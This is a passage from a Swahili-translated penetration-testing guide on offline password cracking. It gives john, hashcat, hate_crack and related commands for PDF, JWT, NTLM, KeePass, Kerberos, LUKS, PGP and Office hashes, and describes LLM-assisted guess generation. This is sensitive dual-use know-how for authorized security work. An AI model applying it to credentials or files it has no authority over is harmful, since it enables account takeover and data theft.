pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt
#pdf2john didn't work well, john didn't know which hash type was
# To permanently decrypt the pdf
sudo apt-get install qpdf
qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

### <span class="translation-source-anchor" id="pdf-owner-password"></span>Nenosiri la Mmiliki wa PDF

Ili kubaini nenosiri la Mmiliki wa PDF, angalia hapa: [https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/](https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/)

### JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack

#Bruteforce using crackjwt.py
python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt

#Bruteforce using john
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>Uvunaji wa NTLM

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### Keepass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Uvunaji wa Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Picha ya Lucks

#### <span class="translation-source-anchor" id="method-1"></span>Mbinu ya 1

Sakinisha: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Mbinu ya 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Mafunzo mengine ya Luks BF: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### Mysql

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Ufunguo binafsi wa PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Ufunguo Mkuu wa DPAPI

Tumia [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) kisha john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Safu Wima Iliyolindwa kwa Nenosiri katika Open Office

Ikiwa una faili ya xlsx yenye safu wima iliyolindwa kwa nenosiri, unaweza kuiondoa ulinzi:

- **Pakia kwenye google drive** na nenosiri litaondolewa kiotomatiki
- Ili **kuliondoa** **mwenyewe**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Vyeti vya PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Zana

**Mifano ya heshi:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Kitambulishi cha heshi

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Orodha za maneno

- **Rockyou**
- [**Orodha za Maneno Zinazowezekana**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Manenosiri**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Zana za Kutengeneza Orodha za Maneno**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Jenereta ya hali ya juu ya mipangilio ya vitufe, yenye herufi msingi, ramani ya vitufe na njia zinazoweza kusanidiwa.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Mabadiliko ya John

Soma _**/etc/john/john.conf**_ na uisanidi

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Mashambulizi ya Hashcat

- **Shambulio la orodha ya maneno** (`-a 0`) kwa kutumia kanuni

**Hashcat** tayari ina **folda yenye kanuni** , lakini unaweza kupata [**kanuni nyingine za kuvutia hapa**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Eleza na tengeneza wasifu wa faili za kanuni

Kanuni za Hashcat hutekeleza opcodes kutoka kushoto kwenda kulia. Hili ni rahisi kulisoma vibaya operesheni zinapotenda katika nafasi ya sifuri: `^e ^h ^t` huweka `e` mwanzoni, kisha `h`, halafu `t`, na hivyo hubadilisha `password` kuwa `thepassword`. Ubadilishaji hulinganisha baiti kwa kuzingatia herufi kubwa na ndogo, kwa hiyo kanuni kama `sa@` haibadilishi chochote kwa `A` kubwa. Jaribu kanuni usizozifahamu kwa maneno msingi wakilishi yenye herufi ndogo, herufi kubwa na mchanganyiko wa herufi kubwa na ndogo kabla ya kutumia muda wa GPU kuzitumia.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) inaweza kuonyesha kila mgombea wa kati na kufupisha usambazaji wa opcode katika faili kamili ya kanuni. Hesabu tuli za opcode huonyesha iwapo faili huongeza zaidi herufi mwishoni, mwanzoni, huzibadilisha, au huzikata. Hazithibitishi kwamba kanuni itafichua nenosiri, lakini husaidia kuchagua seti ya kanuni inayolingana na mifumo ya nenosiri iliyoonekana katika kundi lengwa.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Punguza kanuni zinazojirudia kwa kutumia kumbukumbu za utatuzi

Hali ya utatuzi ya Hashcat hurekodi mabadiliko ya kanuni kando na matokeo ya kawaida ya hali na matokeo. Hali ya `4` huandika `baseword:rule:candidate`; hali ya `5` huongeza orodha ya maneno chanzo. Weka `--debug-file` wazi kila wakati. Vinginevyo, Hashcat hufungua `hashcat.debugfile` katika saraka yake ya wasifu, na kuelekeza stdout kunanasa mtiririko wa dashibodi badala ya rekodi hizi. Faili za utatuzi hufunguliwa katika hali ya kuongeza, kwa hiyo futa au zungusha faili ya zamani kabla ya kipimo kipya na ilinde kwa sababu ina maneno msingi na wagombea katika maandishi wazi.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Tumia `frequency` kutafuta kanuni zinazotumika mara nyingi zaidi, `basewords` kupima ufunikaji wa ingizo tofauti, na `candidates` kuhesabu matokeo tofauti. Kupanga wagombea kwa nafasi mara nyingi ndiyo sehemu bora ya kuanzia unapopunguza kanuni, kwa sababu kanuni inayotumika mara nyingi bado inaweza kuunganisha ingizo nyingi na kuwa wagombea wanaojirudia. Nakili kanuni zenye thamani ya juu zaidi kwenye faili ndogo, iendeshe tena dhidi ya heshi zilizosalia, na ulinganishe ripoti za kila uendeshaji. Hali ya `5` pia huonyesha iwapo kila orodha ya maneno chanzo inachangia maneno msingi yenye manufaa; lazimisha uchanganuzi kwa kutumia `--debug-mode 4` au `--debug-mode 5` wakati koloni kwenye data zinafanya ugunduzi wa kiotomatiki usiwe dhahiri.<sup>[[6]](#references)[[9]](#references)</sup>

- Shambulio la **kiunganishi cha orodha ya maneno**

Inawezekana **kuunganisha orodha 2 za maneno kuwa 1** kwa kutumia hashcat.\
Ikiwa orodha ya 1 ilikuwa na neno **"hello"** na ya pili ilikuwa na mistari 2 yenye maneno **"world"** na **"earth"**. Maneno `helloworld` na `helloearth` yatazalishwa.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Mashambulizi ya kiunganishi yanayoongozwa na sarufi (mfano wa Office iliyosimbwa kwa njia fiche)

Nenosiri linaweza kuwa refu na kuwa na aina kadhaa za herufi, lakini bado likawa na **nafasi ndogo ya utafutaji halisi** linapofuata sarufi inayojulikana. Kwa hati ya Office iliyosimbwa kwa njia fiche iliyopatikana wakati wa tathmini iliyoidhinishwa, `office2john.py` hutoa rekodi ya uthibitishaji wa nenosiri; hili huwezesha kubashiri ndani ya kifaa bila kufungiwa nje, kudhibitiwa kasi, au MFA ya mtandaoni. Hili halivunji usimbaji fiche wa hati.<sup>[[2]](#references)[[5]](#references)</sup>

Ondoa sehemu ya jina la faili ambayo John huweka mwanzoni ili Hashcat ipokee kithibitishaji pekee:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Chagua `-m` kutoka kwenye kiambishi awali kilichotolewa, badala ya kiendelezi cha faili. Hashcat huweka `$office$*2007*`, `$office$*2010*`, na `$office$*2013*` kwenye modi `9400`, `9500`, na `9600`; rekodi za zamani za `$oldoffice$0/$1` na `$oldoffice$3/$4` hutumia modi `9700` na `9800`, mtawalia.<sup>[[3]](#references)</sup>

Ikiwa taarifa kutokana na matumizi tena ya nywila, sera, vidokezo au watu wanaomfahamu mtumiaji zinaonyesha muundo kama `<word><number><optional !><word>`, tengeneza kiambishi awali kinachoweza kuorodheshwa kivyake kama kamusi ya kushoto. Mfano huu hujaribu nambari kuanzia `0` hadi `99`; badilisha masafa na mabadiliko kwa ushahidi kutoka kwenye tathmini.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Modi ya shambulio `1` ya Hashcat huongeza kila mstari wa kamusi ya kulia kwenye kila mstari wa kamusi ya kushoto, kwa hiyo faili zenye mistari `L` na `R` huzalisha watahiniwa `L × R` kabla ya kanuni zozote kutumika. Amri ifuatayo imekusudiwa mahsusi kwa rekodi ya zamani ya `$oldoffice$3/$4`; badilisha modi kwa miundo mingine ya Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Mbinu hii ya uchakataji wa awali inatumika pia kwa miundo mingine inayoweza kuthibitishwa nje ya mtandao: orodhesha tu matumizi yanayowezekana ya herufi kubwa, tarehe, vitenganishi, tarakimu au alama za uakifishaji kwa kipengele kimoja, kisha kiunganishe na kipengele kilichobaki badala ya kujaribu kwa nguvu urefu kamili unaodhaniwa.<sup>[[4]](#references)[[5]](#references)</sup>

- **Shambulio la maski** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Thibitisha faili za `.hcmask` kabla ya kuendesha

Mstari wenye hitilafu unaweza kupotea katikati ya maski halali, kwa hiyo thibitisha faili lote na nafasi yake ya funguo inayokadiriwa kabla ya kuanzisha shambulio. HashcatRosetta huripoti mstari wenye hitilafu na kurudisha hali isiyo sifuri ikiwa maski yoyote si halali, jambo linalofanya ukaguzi huu ufae kwa hati za kiotomatiki au CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Usisanifishe faili za maski kwa kutumia vichanganuzi vya jumla vya CSV au maandishi. Hashcat hutumia seti maalum za herufi `?1` hadi `?8`, huchukulia `#` kama maoni ikiwa tu ndiyo baiti ya kwanza, na huondoa mifululizo ya escape ya backslash kwa hatua moja kabla ya kufasiri tokeni za `?`. Kwa hiyo, nafasi nyeupe zinazoongoza kabla ya `#` ni data ya maski, na escape zinaweza kubadilisha ikiwa mfuatano ni herufi halisi au tokeni ya seti ya herufi.<sup>[[6]](#references)[[9]](#references)</sup>

- Shambulio la Orodha ya Maneno + Maski (`-a 6`) / Maski + Orodha ya Maneno (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Mizunguko ya Hashcat iliyofunzwa kwa lengwa kwa kutumia hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) huratibu mizunguko ya ndani ya Hashcat baada ya kuwa na faili ya heshi na kujua modi yake ya Hashcat. Hashcat yenyewe lazima isakinishwe kando. Nakili hazina pamoja na submodules, endesha `make`, kisha anza kipindi shirikishi; modi ya mfano `1000` ni NTLM, si chaguo-msingi la kila hali. Nakili zilizopo zinahitaji `git submodule update --init --recursive` kabla ya kutumia chaguo za PCFG na PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Jifunze sarufi kutokana na maandishi wazi yaliyorejeshwa.** Endesha mzunguko wa awali wa kamusi/kanuni, kisha ifunze `pcfg_cracker` kwa maandishi wazi yanayohusiana na lengwa. Weka `pcfgRuleset` katika `config.json` iwe kanuni iliyofunzwa, kisha chagua PCFG (menyu `20`) ili kutiririsha miundo inayowezekana kwenda Hashcat, au PRINCE-LING (`21`) ili kuunda orodha ya msingi ya PRINCE inayoongozwa na sarufi. Weka kikomo cha jenereta hizo mbili kwa kutumia `pcfgMaxCandidates` na `pcfgPrinceLingMaxCandidates`; hate_crack haikufunzi sarufi. PCFG hujifunza uwezekano wa miundo kama vile neno la msingi pamoja na tarakimu na alama, tofauti na sarufi isiyobadilika katika [mfano wa combinator](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Spoonman hutengeneza sheria kwa kurudi nyuma kutoka kwa nywila zinazojulikana.** Spoonman (menyu `22`) huchukua mkusanyiko wa maandishi wazi, ikijumuisha faili ya sasa ya kipindi cha `.out` isiyo tupu, na kutengeneza maneno-msingi ya herufi ndogo pamoja na sheria za Hashcat zinazounda upya nywila zilizoonekana. Hupanga sheria kulingana na idadi ya nywila za mkusanyiko ambazo zinaweza kuzalisha. Anza na kiwango kinachofunika asilimia 50 ya juu, na panua tu ikiwa nafasi ya funguo inayoongezwa inahalalishwa; changanya maneno-msingi yaliyotokana na maneno mengine yanayofaa pale ambapo shina linalokosekana, badala ya ubadilishaji, ndilo linalopunguza ufunikaji. Hashcat hukubali kiwango cha juu cha vitendaji 31 kwa kila sheria, na alfabeti yake ya nafasi hushughulikia faharasa za `0`–`35` pekee; Spoonman hutumia neno-msingi halisi na sheria isiyofanya mabadiliko wakati nywila haiwezi kusimbuliwa. Mikusanyiko mikubwa sana inaweza kufikia kikomo cha kihesabu cha kumbukumbu iliyowekewa ukomo, kwa hiyo soma kiwango cha ufunikaji kilichoripotiwa badala ya kudhani kuwa uundaji upya umekamilika. Tazama [Tabia ya sheria za Hashcat](#explain-and-profile-rule-files) kabla ya kutumia tena matokeo kivyake.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Chagua jenereta kulingana na ushahidi uliopo.** OMEN (`13`) hufunza modeli ya mabadiliko ya herufi kutoka kwenye orodha ya nywila na kuorodhesha makisio kulingana na uwezekano, kwa kikomo cha `omenMaxCandidates`. Brute force ya Markov (`15`) inaweza badala yake kuunda jedwali la `.hcstat2` kutoka kwa nywila zilizopasuliwa za `.out` za sasa au orodha iliyochaguliwa, kisha kujaribu masafa ya urefu yanayoongezeka hatua kwa hatua. Pale ambapo taarifa kuhusu lengwa ni maandishi badala ya nywila, N-gram (`16`) huingiza mkusanyiko, ikijumuisha ingizo la gzip, kwenye `ngramX.bin`; ukubwa chaguomsingi wa kundi ni tatu. Hizi ni njia mbadala, si nakala tatu za orodha ileile ya makisio.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Panua vikundi vidogo vinavyowezekana pekee.** Permutation (`17`) hupanga upya kila herufi katika kila neno la ingizo, kwa hiyo hata neno moja lenye herufi nane hutoa mipangilio `8!`. Combipow (`19`) hutoa michanganyiko ya sehemu isiyo tupu kutoka kwenye kundi dogo la maneno ya kauli-siri; `-s` huingiza nafasi na zana hukataa zaidi ya mistari 63 ya ingizo. Combinator (`6`) inaweza kuunganisha orodha nyingi za maneno kwa vitenganishi kupitia `--sepFill`; uunganishaji wa kawaida wa orodha mbili unashughulikiwa na [combinator asilia ya Hashcat](#hashcat-attacks) hapo juu.<sup>[[13]](#references)[[14]](#references)</sup>

**Panga mashambulizi kulingana na mrejesho.** Fingerprint (`5`) hupanua kwa kurudiwa nywila mpya zilizopasuliwa kwa urefu wa vipande unaoongezeka, badala ya kupanua tena mkusanyiko mzima kila raundi; kizingiti chake cha nafasi ya funguo ya michanganyiko huruka jaribio la `-a 1` lililo kubwa kupita kiasi. Hybrid (`7`) hujaribu mapambo ya gharama nafuu zaidi ya `?s?d` kabla ya vinyago vipana vya kuongeza mwanzo/mwisho vya `?a`, huku `hcatHybridMaxRuntime` ikiweka kikomo cha muda wa uendeshaji. Hili ni muhimu kwa sababu gharama ya jaribio mseto ni ukubwa wa orodha ya maneno ukizidishwa kwa nafasi ya kinyago, kwa hiyo kinyago kipana dhidi ya orodha kubwa kinaweza kuzidi sana gharama ya majaribio ya awali.<sup>[[13]](#references)[[14]](#references)</sup>

**Tengeneza makisio kutoka kwa nywila zilizopatikana kwa kutumia LLM ya ndani.** Baada ya jaribio la awali kutoa faili ya `<hashfile>.out` isiyo tupu, shambulizi la LLM la hate_crack (menyu kuu `12`, menyu ndogo ya **Nywila zilizopasuliwa** `3`) linaweza kubaini maneno-msingi mahususi kwa lengwa, miaka, viambishi tamati na matumizi ya herufi kubwa/ndogo, kisha kuwasilisha makisio mapya kwa Hashcat. Mikusanyiko midogo inaweza kujumuisha maandishi wazi yaliyopatikana ndani ya kidokezo cha modeli; mikusanyiko mikubwa zaidi hufupishwa kuwa takwimu badala yake. Hii hujumlisha desturi zilizoonekana badala ya kurudia tu [sheria](#explain-and-profile-rule-files) au [vinyago](#hashcat-attacks) vilivyowekwa hapo juu.<sup>[[13]](#references)[[14]](#references)</sup>

Sanidi modeli ya Ollama ya ndani ambayo tayari inahudumiwa katika `.env` ya hate_crack; haipakui modeli kiotomatiki. `OLLAMA_NO_CLOUD=true` hukataa modeli zilizoainishwa kuwa za wingu na anwani za vituo vya mwisho vilivyo nje ya mtandao wa ndani. Kutumia kituo cha mwisho cha localhost pekee hakutoshi: Ollama inaweza kuelekeza modeli ya `-cloud` kwa seva ya mbali, na vidokezo vinaweza kuwa na maandishi wazi yaliyopatikana au takwimu za mkusanyiko. Mpangilio huu bado huruhusu vituo vya mwisho vya mtandao binafsi na hauwezi kuondoa uwezekano wa proksi ya usafirishaji, kwa hiyo hakiki njia ya uelekezaji kabla ya kutuma data ya mteja.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Linganisha idadi ya makisio yanayopatikana na majaribio ya gharama nafuu zaidi ya sheria, kinyago na modeli zilizofunzwa kwa lengwa kabla ya kutenga bajeti kubwa zaidi. Modeli huzalisha makisio; Hashcat bado huyajaribu dhidi ya heshi.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Modi za Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Kuvunja heshi za Linux - faili ya /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Kuvunja heshi za Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Kuvunja heshi za programu za kawaida

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Ndani ya GoBruteforcer: mipangilio chaguomsingi ya seva iliyozalishwa na AI, manenosiri dhaifu, na kampeni zinazolenga kripto](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Msimbo chanzo wa kigeuzi cha John the Ripper `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Heshi za mfano za Hashcat na modi za Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Shambulio la mchanganyiko la Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Upangaji wa mali za vitambulisho vya kuingia](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Hazina ya HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Utekelezaji wa faili ya utatuzi wa Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Msaada wa mstari wa amri wa Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Kusoma Jiwe la Rosetta la Kuvunja Manenosiri](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Hazina ya PCFG Cracker na jinsi ya kuitumia](https://github.com/lakiw/pcfg_cracker)
- [11] [Hazina ya OMEN na mwongozo wa mtumiaji](https://github.com/RUB-SysSec/OMEN)
- [12] [Ripoti ya awali ya tatizo la Spoonman na usanifu wa utohozi wa kanuni](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Hazina ya hate_crack na nyaraka za mashambulizi](https://github.com/trustedsec/hate_crack)
- [14] [Yaliyobadilika katika hate_crack tangu toleo la 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Sera ya hate_crack ya mahali pa kutuma LLM](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Jinsi ya kutumia bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Mafunzo ya bkcrack kwa kutumia maandishi ya wazi yanayojulikana](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Hazina ya BruteSpray na jinsi ya kuitumia](https://github.com/x90skysn3k/brutespray)
- [19] [Hazina ya bruter na jinsi ya kuitumia](https://github.com/vflame6/bruter)
- [20] [Mwongozo wa mtumiaji wa Cobalt Strike: Kuanzisha Seva ya Timu](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Mipangilio ya Neo4j: `dbms.security.auth_max_failed_attempts` na `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Kufungiwa kwa akaunti ya Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
